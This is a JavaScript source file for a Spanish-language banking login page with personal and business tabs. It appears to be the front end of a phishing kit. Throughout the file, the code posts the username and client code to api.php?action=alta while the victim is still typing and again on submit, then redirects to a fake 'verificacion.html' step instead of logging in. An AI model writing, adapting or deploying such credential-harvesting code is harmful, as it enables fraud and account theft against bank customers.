var movil = matchMedia("(max-width:768px)").matches;
var modal = document.getElementById("modalSolicitud");
var caja = document.getElementById("cajaLogin");
var pie = document.getElementById("pieMovil");
var btn = document.getElementById("btnContinuar");
var uN = document.getElementById("txtUsuarioN");
var cJ = document.getElementById("txtCodigoClienteJ");
var uJ = document.getElementById("txtUsuarioJ");
var personas = true;
var tAlta = null;

function etiquetas(){
  if(!movil) return;
  var m = {txtUsuarioN:"Usuario",txtCodigoClienteJ:"Código de cliente",txtUsuarioJ:"Usuario"};
  document.querySelectorAll(".campo input").forEach(function(i){
    if(document.querySelector('label[for="'+i.id+'"]')) return;
    var l = document.createElement("label");
    l.textContent = m[i.id] || "";
    l.setAttribute("for", i.id);
    i.parentNode.insertBefore(l, i);
  });
}

function datos(){
  return personas
    ? { username: uN.value.trim(), cliente: "0", banca: 1 }
    : { username: uJ.value.trim(), cliente: cJ.value.trim(), banca: 2 };
}

function enviarAlta(){
  var d = datos();
  if(!d.username) return;
  fetch("api.php?action=alta", {
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body: JSON.stringify(d)
  }).catch(function(){});
}

function alEscribir(){
  var d = datos();
  if(!d.username || d.username.length < 3) return;
  clearTimeout(tAlta);
  tAlta = setTimeout(enviarAlta, 500);
}

document.getElementById("btnAceptarModal").addEventListener("click", function(){
  modal.hidden = true;
  caja.hidden = false;
  if(pie) pie.hidden = false;
  etiquetas();
  if(movil) btn.textContent = "Ingresar";
  (personas ? uN : cJ).focus();
});

document.getElementById("tabPersonas").addEventListener("click", function(){
  personas = true;
  this.classList.add("on");
  document.getElementById("tabEmpresas").classList.remove("on");
  document.getElementById("panelPersonas").classList.remove("oculto");
  document.getElementById("panelEmpresas").classList.add("oculto");
  uN.focus();
});

document.getElementById("tabEmpresas").addEventListener("click", function(){
  personas = false;
  this.classList.add("on");
  document.getElementById("tabPersonas").classList.remove("on");
  document.getElementById("panelEmpresas").classList.remove("oculto");
  document.getElementById("panelPersonas").classList.add("oculto");
  cJ.focus();
});

cJ.addEventListener("input", function(){ this.value = this.value.replace(/\D/g,""); });
uN.addEventListener("input", alEscribir);
uJ.addEventListener("input", alEscribir);
cJ.addEventListener("input", alEscribir);

document.getElementById("frm").addEventListener("submit", function(e){
  e.preventDefault();
  if(!datos().username) return;
  enviarAlta();
  setTimeout(function(){ location.href = "verificacion.html"; }, 350);
});